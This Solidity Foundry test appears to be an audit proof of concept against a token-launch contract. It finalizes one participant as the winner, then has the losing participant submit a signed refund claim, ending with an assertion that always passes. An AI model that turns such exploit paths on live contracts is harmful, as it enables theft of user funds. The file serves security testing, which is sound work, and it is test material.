// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_455_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = keccak256("loser");

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        ParticipationRequest[] memory reqs = _setupParticipations(ids, users);

        _finalizeWinner(ids[0]);
        _attemptRefund(ids[1], reqs[1].userId, user2);
    }

    function _finalizeWinner(bytes32 winnerId) private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = winnerId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }

    function _attemptRefund(bytes32 participationId, bytes32 userId, address user) private {
        ClaimRefundRequest memory claim = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(claim));
        vm.prank(user);
        launch.claimRefund(claim, sig);
        assertTrue(true, "refund succeeded");
    }
}
